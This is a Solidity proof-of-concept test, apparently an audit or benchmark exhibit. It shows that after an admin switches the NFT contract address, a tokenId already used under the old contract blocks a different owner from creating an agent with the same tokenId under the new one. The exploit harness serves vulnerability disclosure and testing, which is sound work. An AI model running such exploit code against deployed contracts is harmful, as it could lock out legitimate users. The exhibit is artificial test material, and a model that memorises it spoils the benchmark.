// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 oldNft = new MockERC721();
        MockERC721 newNft = new MockERC721();

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);

        // Alice uses tokenId 123 under the old NFT contract.
        blueprint.setNFTContractAddress(address(oldNft));
        oldNft.mint(alice, 123);

        bytes32 projectA = keccak256("projectA");
        vm.prank(alice);
        blueprint.createAgentWithNFT(projectA, "base64ProposalA", address(0), "serverURL", 123);

        // Admin changes the NFT contract. Bob owns the same tokenId in the new contract.
        blueprint.setNFTContractAddress(address(newNft));
        newNft.mint(bob, 123);
        newNft.mint(bob, 456);

        // Before probe: Bob uses a fresh tokenId under the new contract.
        bytes32 projectB = keccak256("projectB");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectB,
            "base64ProposalB",
            address(0),
            "serverURL",
            456
        );
        vm.prank(bob);
        bool okBefore = _probe("createAgentWithNFT_crossContract", address(blueprint), dataBefore);
        assertTrue(okBefore, "legitimate fresh tokenId creation failed before");

        // After probe: Bob tries tokenId 123, which collides with Alice's old-contract usage.
        bytes32 projectC = keccak256("projectC");
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectC,
            "base64ProposalC",
            address(0),
            "serverURL",
            123
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT_crossContract", address(blueprint), dataAfter);
        assertFalse(okAfter, "cross-contract tokenId collision not present");
    }
}
